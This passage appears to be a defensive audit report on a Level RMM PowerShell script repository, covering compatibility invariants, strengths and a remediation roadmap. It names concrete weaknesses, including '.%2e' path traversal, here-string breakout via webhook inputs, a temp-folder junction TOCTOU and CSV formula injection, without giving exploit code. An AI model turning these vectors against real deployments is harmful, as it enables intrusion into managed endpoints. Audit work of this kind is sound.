  2. `Set-WindowsLapsConfig.ps1:138-140` writes `AdministratorAccountName` when `-AdministratorAccountName` is non-empty, but does not remove a previously configured `AdministratorAccountName` registry value when omitted (contradicting its `-DryRun` preview `'(default built-in)'` at line `114`).
  3. `tools/validate_repo.py` ignores `file://` Markdown links (`line 554`), checks only `b"\r\n"` (`line 182`, missing standalone `\r`), omits PS 7 ternary `? :` from `PS7_SYNTAX_PATTERNS` (`lines 116-125`), and leaves `plugin.json` unknown-key enforcement only in `tests/test_repo_structure.py` rather than `validate_skills()` (`lines 478-485`).
- **Remediation**:
  - Enumerate loaded non-system `Registry::HKEY_USERS\S-1-5-21-*` hives (and user Startup directories) in `Find-RemoteAccessTools.ps1` and `Get-PersistenceAudit.ps1`.
  - Call `Remove-ItemProperty -LiteralPath $policyPath -Name 'AdministratorAccountName' -ErrorAction SilentlyContinue` in `Set-WindowsLapsConfig.ps1` when `$cleanAdmin -eq ''` (or add `-UseBuiltInAdmin`).
  - Reject `file://` links, bare `\r` bytes, and disallowed `plugin.json` / `SKILL.md` frontmatter keys directly in `tools/validate_repo.py`.

---

## 4. Repo-Specific Invariant Audit

| Invariant | Status | Evidence & Notes |
| :--- | :--- | :--- |
| **0. Git SHA-256 Object Format** | **PASS** | `git rev-parse --show-object-format` confirms `sha256` (`HEAD` is 64-char `5d97bbd7...`). Zero hardcoded 40-char SHA-1 commit regexes exist in `tools/`, `tests/`, or `scripts/`. `.github/workflows/ci.yml` uses SHA-256-compatible `actions/checkout` v7.0.1. |
| **1. PowerShell 5.1 & 7+ Dual Compatibility** | **PASS** | Swept all `.ps1`, `.psm1`, and `.psd1` files: zero uses of `&&`, `||`, `??`, `?.`, ternary `? :`, `[Convert]::ToHexString`, `[RandomNumberGenerator]::Fill`, `[CryptographicOperations]::FixedTimeEquals`, or `ConvertFrom-Json -AsHashtable`. `Generic.List` outputs consistently call `.ToArray()`. All files are BOM-free UTF-8 with LF endings. CI runs AST + `PSScriptAnalyzer` (`PSUseCompatibleSyntax` `5.1` & `7.4`) + offline API E2E tests on both Windows PowerShell 5.1 and PowerShell 7. |
| **2a. Explicit Exit Codes & `Set-StrictMode -Version Latest`** | **PASS** | Verified across all 47 production scripts + `template.ps1`: 100% declare `Set-StrictMode -Version Latest` and `$ErrorActionPreference = 'Stop'`, wrap execution in `try`/`catch`, and emit explicit `exit 0`/`exit 1`/`exit 2` matching `.meta.json` `exit_codes`. |
| **2b. `LOCAL SYSTEM` Execution Assumptions** | **PARTIAL (`L-03`, `L-11`)** | WinGet scripts (`Install-WingetPackage.ps1`, `Invoke-WingetUpgradeAll.ps1`, `Test-WingetPackage.ps1`) properly resolve `WindowsApps\Microsoft.DesktopAppInstaller_*_8wekyb3d8bbwe\winget.exe` without relying on user `PATH`. However, `Invoke-TempCleanup.ps1` has a `C:\Windows\Temp` junction TOCTOU (`L-03`), and `Find-RemoteAccessTools.ps1` / `Get-PersistenceAudit.ps1` omit `HKEY_USERS` (`L-11`). |
| **2c. `{{VariableName}}` Pre-Execution Injection Safety** | **PARTIAL (`L-04`)** | Production scripts avoid embedding raw `{{...}}` inside `param()` defaults and validate inputs (`PackageId`, `ServiceName`, `MacAddress`, `TargetCidr`, `NewName`, `UserName`) with strict regexes/parsers. However, documented `@' ... '@` here-string wrapping in `knowledge/scripting-and-variables.md` can still be escaped at parse time by multi-line `'@` webhook/custom-field inputs (`L-04`). |
| **2d. Timeouts (`<= 100s` or documented) & `-DryRun`/`-WhatIf`** | **PASS** | All 15 mutating production scripts (`"mutates_system": true`) implement `-DryRun` (and module write cmdlets use `SupportsShouldProcess`, with `ConfirmImpact = 'High'` on destructive `Remove-*` cmdlets). All 10 scripts exceeding 100s declare explicit `timeout_seconds` (`120`..`900`) in `.meta.json`. |
| **3a. API v2 Raw `Authorization` Header (No `Bearer `)** | **PARTIAL (`L-01`)** | `Invoke-LevelApiRequest` (`api/LevelRmm/LevelRmm.psm1:349`) sends the raw key in `Authorization` with no `Bearer ` prefix, sets `MaximumRedirection = 0`, and enforces TLS 1.2 on PS 5.1 Desktop. Needs `api.level.io` host allowlist and webhook session-header isolation (`L-01`) plus `.%2e` path guard (`L-02`). |
| **3b. Webhook HMAC Constant-Time Raw-Byte Verification** | **PASS (minor `L-07`)** | `Test-LevelWebhookSignature` (`LevelRmm.psm1:1168-1225`) and `Test-WebhookPayload.ps1` verify `sha256=<lowercase_hex>` over exact raw bytes (`-RawBodyBytes` / `[IO.File]::ReadAllBytes`) using bitwise constant-time `Test-ConstantTimeEquality`. Minor hardening recommended on `$keyBytes` zeroing and max header length (`L-07`). |
| **4 & 5. Metadata, Blueprint, Catalog & Skill Parity** | **PASS (minor `L-06`)** | `tools/validate_repo.py` passes (`180` files, `0` errors); `docs/CATALOG.md` matches `tools/build_catalog.py --check`; all 3 `skills/*/SKILL.md` files match `docs/*.md` human guides and `plugin.json` / `.agents/skills.json` schemas. Mock server payload schemas should be synced to `api/schema/level-v2-rest-api.json` (`L-06`). |

---

## 5. Strengths & Verified-Clean Areas

- **Thorough Dual-Engine PowerShell Engineering**: Consistent avoidance of PS 5.1 pitfalls across 50+ PowerShell files — BOM-free `UTF8Encoding($false)` file writes, `.ToArray()` on `Generic.List[object]` instances, explicit `Set-Variable -Name 'LASTEXITCODE' -Scope Global -Value -1` around native binaries, `sfc.exe` UTF-16 null-byte stripping (`Repair-WindowsComponentStore.ps1:59`), and ADSI `WinNT://` fallbacks for orphaned SIDs in local Administrators (`Get-LocalAdminAudit.ps1:45-82`, `Disable-LocalUserAccount.ps1:90-104`).
- **Self-Protection & Destructive Action Guards**: `Repair-WindowsService.ps1:48-51, 65-68` explicitly refuses to stop or restart the `Level` agent service; `Clear-StaleUserProfile.ps1:49-56` and `Disable-LocalUserAccount.ps1:39-60` protect system, service, loaded, and well-known RID (`500`/`501`/`503`/`504`) accounts by both name and SID; `Get-BitLockerRecoveryStatus.ps1:31, 63` inspects protector types without ever emitting recovery passwords.
- **Cursor Pagination & Cycle Protection**: `Get-LevelPagedList` (`LevelRmm.psm1:411-548`) supports forward (`starting_after`) and chronological backward (`ending_before`) cursor pagination, `-TotalLimit` slicing, `HashSet` duplicate/cycle cursor detection, and truncation warnings.
- **Dual-OS CI Pipeline**: `.github/workflows/ci.yml` pins actions by commit SHA with `persist-credentials: false`, least-privilege `contents: read`, job timeouts, and executes real HTTP loopback integration tests under both `powershell.exe` (5.1) and `pwsh` (7).

---

## 6. Prioritized Remediation Roadmap

### `P0` — Immediate Security Fixes (Before Production Use)
1. **Enforce `api.level.io` Host Allowlist & Webhook Header Isolation (`L-01`)**: Restrict `Test-AllowedApiBaseUrl` to `api.level.io` by default (requiring explicit `-AllowCustomHost` / `LEVEL_API_ALLOW_CUSTOM_HOST=1` for custom HTTPS hosts), block cross-origin `-BaseUrl` overrides on authenticated sessions, and default `Invoke-LevelAutomationWebhook` to unauthenticated when `-BaseUrl` differs from the connected session origin.
2. **Close Mixed-Encoding `/.%2e/` Traversal & Single-Dot `-Id '.'` Normalization (`L-02`)**: Iteratively unescape and reject `%2e`, `.` and `..` path segments, `\x7F`, and verify `$uriBuilder.Uri.AbsolutePath` stays within the base URL path prefix; validate resource `-Id` parameters with `Assert-LevelResourceId`.
3. **Eliminate `C:\Windows\Temp` Junction TOCTOU in `Invoke-TempCleanup.ps1` (`L-03`)**: Re-verify ancestor non-reparse attributes immediately prior to unlinking or use handle-relative Win32 deletion with `FILE_FLAG_OPEN_REPARSE_POINT`.

### `P1` — High-Value Security & API Contract Hardening
4. **Harden Pre-Execution Variable Binding & Script Library Defaults (`L-04`)**: Document parse-time newline + `'@` breakout constraints in `knowledge/scripting-and-variables.md`, mandate authenticated/validated webhook callers in `wake-on-lan.json`, and add safe `Resolve-LevelVariable` fallback patterns for Script Library execution.
5. **Fix `Get-LocalAdminAudit.ps1` Domain/Empty-Allowlist Logic & Defender Monitor Blueprint (`L-05`)**: Scope bare leaf-name matches strictly to local machine accounts, support RID/SID baseline checks, and separate read-only Defender health checks from mutating remediation in `windows-admin-and-auth-security.json`.
6. **Align `Get-OpenAlertsReport.ps1` & `mock_level_api.py` with OpenAPI v2 (`L-06`)**: Default `Get-OpenAlertsReport.ps1` to `-Status 'active'` and bring `mock_level_api.py` resource payloads into strict conformance with `api/schema/level-v2-rest-api.json`.
7. **Complete Error Redaction, Secret Byte Zeroing & Locale-Safe Diagnostics (`L-07`, `L-08`)**: Scrub `$plainKey` and unprefixed webhook paths in `Protect-LevelErrorText`, zero `$keyBytes` and cap `$SignatureHeader` length in `Test-LevelWebhookSignature`, and make `Get-TimeSyncStatus.ps1` / `Set-AlwaysOnPowerPolicy.ps1` resilient on non-English Windows locales.

### `P2` — Polish, Coverage & Validator Completeness
8. **Sync Lock Helper Docs, CSV Sanitization, Per-User Hive Audits & Validator Rules (`L-09`, `L-10`, `L-11`)**: Reconcile `Invoke-WithLevelScriptLock` and `knowledge/script-patterns.md`, flatten `tags` and escape CSV formula prefixes in inventory exports, scan `HKEY_USERS` in RAT/persistence audits, clear omitted `AdministratorAccountName` in LAPS config, and add `file://`, bare `\r`, ternary, and `plugin.json` field checks to `tools/validate_repo.py`.
